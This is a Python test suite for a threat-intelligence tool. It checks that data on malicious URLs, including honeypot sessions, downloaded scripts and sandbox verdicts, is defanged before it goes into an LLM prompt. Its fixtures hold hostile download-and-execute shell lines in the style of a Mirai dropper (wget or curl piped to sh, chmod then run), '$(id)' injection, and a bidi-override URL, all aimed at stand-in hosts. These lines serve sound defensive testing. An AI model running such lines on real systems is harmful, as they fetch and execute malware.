import json
import re

import pytest

from common.llm import llm_context, llm_sanitize
from common.llm.llm_context import build_context
from tests.factories import (
    insert_content,
    insert_discovered,
    insert_download,
    insert_observation,
    insert_session,
    insert_source,
    insert_url,
)

URL = "http://evil.test/a.sh"
SCRIPT = b"#!/bin/sh\ncd /tmp; wget http://203.0.113.7/bins/mips -O m; chmod +x m; ./m\n"


def all_text(context):
    return json.dumps(context, ensure_ascii=False)


def test_l0_only_contains_the_escaped_url(db, config):
    insert_url(db, URL)

    context = build_context(db, config, URL, ["L0"])

    assert context == {"levels": ["L0"], "url": "hxxp://evil[.]test/a.sh", "content_id": None}


def test_l0_is_always_included(db, config):
    insert_url(db, URL)

    assert build_context(db, config, URL, ["L1"])["levels"] == ["L0", "L1"]


def test_default_levels_come_from_the_config(db, make_config):
    insert_url(db, URL)

    context = build_context(db, make_config(llm_context_levels=["L0", "L2"]), URL)

    assert context["levels"] == ["L0", "L2"] and "sessions" in context and "metadata" not in context


def test_unknown_level_and_unknown_url_are_errors(db, config):
    insert_url(db, URL)
    with pytest.raises(ValueError, match="L9"):
        build_context(db, config, URL, ["L0", "L9"])
    with pytest.raises(ValueError, match="not in the database"):
        build_context(db, config, "http://other.test/", ["L0"])


def test_l1_metadata(db, config):
    insert_url(db, URL, occurrences=3, status="active", last_active="2026-01-01")
    insert_source(db, URL, "Warden")
    insert_source(db, URL, "GEANT T-Pot")
    insert_observation(db, URL, honeynet="CESNET Hugo")
    insert_observation(db, URL, honeynet="CESNET Hugo", observed_at="2026-01-02T00:00:00+00:00")
    insert_url(db, "http://drop.test/x86")
    insert_discovered(db, "http://drop.test/x86", URL)  # found in the content of URL
    insert_url(db, "http://parent.test/i.sh")
    insert_discovered(db, URL, "http://parent.test/i.sh")

    meta = build_context(db, config, URL, ["L1"])["metadata"]

    assert meta["occurrences"] == 3 and meta["status"] == "active"
    assert meta["sources"] == ["GEANT T-Pot", "Warden"]
    assert meta["honeynets"] == ["CESNET Hugo"] and meta["observations"] == 2
    assert meta["found_in_content_of"] == ["hxxp://parent[.]test/i.sh"]
    assert meta["urls_found_in_its_content"] == 1
    assert meta["urls_found_in_its_content_sample"] == ["hxxp://drop[.]test/x86"]


def test_l2_sessions_are_defanged_and_deduplicated(db, config):
    insert_url(db, URL)
    insert_session(db, "cd /tmp; wget http://evil.test/a.sh | sh", urls=[URL])
    # the same session once cleaned
    insert_session(db, "cd /tmp; wget http://evil.test/a.sh | sh\x1b[0m", urls=[URL])

    sessions = build_context(db, config, URL, ["L2"])["sessions"]

    assert sessions == {
        "count": 1,
        "omitted": 0,
        "sessions": ["cd /tmp; wget hxxp://evil[.]test/a.sh [|] sh"],
    }


def test_l2_sessions_are_limited_in_total(db, make_config):
    insert_url(db, URL)
    for i in range(3):
        insert_session(db, f"echo {i}" + "x" * 30, urls=[URL])

    sessions = build_context(db, make_config(llm_max_session_chars=50), URL, ["L2"])["sessions"]

    assert sessions["count"] == 3 and len(sessions["sessions"]) == 2 and sessions["omitted"] == 1
    assert sessions["sessions"][1].endswith(llm_sanitize.TRUNCATED)


def test_l2_without_sessions(db, config):
    insert_url(db, URL)

    sessions = build_context(db, config, URL, ["L2"])["sessions"]

    assert sessions == {"count": 0, "omitted": 0, "sessions": []}


def test_l3_text_content_has_a_defanged_excerpt(db, config, content_dir):
    insert_url(db, URL)
    content_id = insert_content(
        db,
        SCRIPT,
        content_dir=content_dir,
        file_category="script",
        magika_label="shell",
        magika_description="Shell script",
    )
    insert_download(
        db,
        URL,
        content_id,
        source_ip="203.0.113.7",
        response_headers=json.dumps({"Content-Type": "text/x-sh", "Set-Cookie": "x=1"}),
    )

    context = build_context(db, config, URL, ["L3"])

    assert context["content_id"] == content_id
    content = context["content"]
    assert content["downloaded"] is True and content["versions"] == 1
    assert content["content_changed"] == 0
    latest = content["latest_content"]
    assert latest["category"] == "script" and latest["type"] == "shell"
    assert latest["served_from_ip"] == "203.0.113[.]7"
    assert latest["headers"] == {"Content-Type": "text/x-sh"}
    assert latest["excerpt"] == (
        "#!/bin/sh\ncd /tmp; wget hxxp://203.0.113[.]7/bins/mips -O m; chmod +x m; ./m"
    )


def test_l3_excerpt_is_truncated(db, make_config, content_dir):
    insert_url(db, URL)
    content_id = insert_content(
        db, b"echo " + b"a" * 500, content_dir=content_dir, file_category="script"
    )
    insert_download(db, URL, content_id)

    excerpt = build_context(db, make_config(llm_max_content_chars=20), URL, ["L3"])["content"][
        "latest_content"
    ]["excerpt"]

    assert excerpt == "echo " + "a" * 15 + llm_sanitize.TRUNCATED


def test_l3_binary_content_has_metadata_only(db, config, content_dir):
    insert_url(db, URL)
    content_id = insert_content(
        db,
        b"\x7fELF\x02\x01\x01\x00" * 10,
        content_dir=content_dir,
        file_category="executable",
        magika_label="elf",
    )
    insert_download(db, URL, content_id)

    latest = build_context(db, config, URL, ["L3"])["content"]["latest_content"]

    assert latest["category"] == "executable" and "excerpt" not in latest


def test_l3_missing_file_is_noted(db, config):
    insert_url(db, URL)
    content_id = insert_content(db, SCRIPT, file_category="script")  # file not written
    insert_download(db, URL, content_id)

    latest = build_context(db, config, URL, ["L3"])["content"]["latest_content"]

    assert latest["excerpt"] is None and latest["excerpt_note"] == "stored content not available"


def test_l3_failed_downloads_only(db, config):
    insert_url(db, URL)
    insert_download(db, URL, None, fetch_error="Connection timed out")

    context = build_context(db, config, URL, ["L3"])

    assert context["content_id"] is None
    assert context["content"]["downloaded"] is False and "latest_content" not in context["content"]
    assert context["content"]["last_fetch"]["failure"]


def test_l3_without_downloads(db, config):
    insert_url(db, URL)

    assert build_context(db, config, URL, ["L3"])["content"] == {"downloaded": False}


def test_l4_external_facts(db, config, content_dir):
    vt = {"malicious": 1, "harmless": 60, "undetected": 20}
    insert_url(db, URL, vt_stats=json.dumps(vt))
    sandbox_info = {
        "hybrid_analysis": {
            "http_status": 200,
            "tested": True,
            "overview": {
                "verdict": "malicious",
                "threat_score": 100,
                "vx_family": "Mirai",
                "tags": ["mirai"],
            },
        }
    }
    content_id = insert_content(
        db,
        SCRIPT,
        content_dir=content_dir,
        file_category="script",
        sandbox_info=json.dumps(sandbox_info),
    )
    insert_download(db, URL, content_id)

    context = build_context(db, config, URL, ["L4"])

    assert "content" not in context and context["content_id"] == content_id
    external = context["external"]
    assert external["virustotal_url"] == vt and external["virustotal_content"] is None
    assert external["hybrid_analysis"] == {
        "analysed": True,
        "verdict": "malicious",
        "threat_score": 100,
        "family": "Mirai",
        "tags": ["mirai"],
    }


def test_l4_without_content(db, config):
    insert_url(db, URL)

    assert build_context(db, config, URL, ["L4"])["external"] == {
        "virustotal_url": None,
        "threat_label": None,
    }


def test_full_context_contains_no_live_indicator_or_control_character(db, config, content_dir):
    url = "http://evil.test/\u202ea b.sh"
    insert_url(db, url)
    insert_source(db, url, "Warden")
    insert_session(
        db, "wget http://evil.test/x86\x1b[31m; curl https://198.51.100.1/a|sh; $(id)", urls=[url]
    )
    content_id = insert_content(
        db,
        b"#!/bin/sh\nwget ftp://evil.test/x \x07| bash\n",
        content_dir=content_dir,
        file_category="script",
    )
    insert_download(db, url, content_id)

    text = all_text(build_context(db, config, url, list(llm_context.LEVELS)))

    assert not re.search(r"(?i)\b(https?|ftp)://", text)
    assert "198.51.100.1" not in text and "| sh" not in text and "$(" not in text
    # no control / bidi characters
    assert not re.search(r"\\u00(0[0-8]|1[0-9a-f]|7f)|\\u202e", text)
